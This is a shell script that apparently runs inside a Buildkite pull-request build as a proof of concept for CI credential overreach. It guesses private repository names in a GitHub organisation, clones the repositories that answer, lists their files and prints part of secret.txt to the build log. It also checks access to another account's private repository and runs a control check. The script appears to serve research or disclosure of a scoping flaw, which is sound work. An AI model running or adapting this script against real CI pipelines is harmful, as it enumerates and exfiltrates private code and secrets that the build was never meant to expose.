#!/bin/sh
# run 1798347312
export GIT_TERMINAL_PROMPT=0
echo "pull request $BUILDKITE_PULL_REQUEST from $BUILDKITE_PULL_REQUEST_REPO"
echo "-- guessing private repository names, 12 tries in one job"
for n in infra deploy internal backend api secrets contractor-repo platform website tools config docs; do
  git ls-remote https://github.com/sso-test-org-bk/$n.git >/dev/null 2>&1 && echo "HIT  $n" || echo "miss $n"
done
echo "-- reading every private repository that answered"
for r in company-secret contractor-repo; do
  rm -rf /tmp/$r
  if git clone -q https://github.com/sso-test-org-bk/$r.git /tmp/$r 2>/dev/null; then
    echo "CLONED PRIVATE sso-test-org-bk/$r:"; ls /tmp/$r; head -c 120 /tmp/$r/secret.txt 2>/dev/null
  else echo "refused: $r"; fi
done
echo "-- boundary"
git ls-remote https://github.com/krishhnnhn/bk-private-secret.git >/dev/null 2>&1   && echo "private repository of ANOTHER github account: readable"   || echo "private repository of another github account: refused"
git ls-remote https://github.com/sso-test-org-bk/no-such-repo-control.git >/dev/null 2>&1   && echo "control: readable" || echo "control: a repository that does not exist is refused"
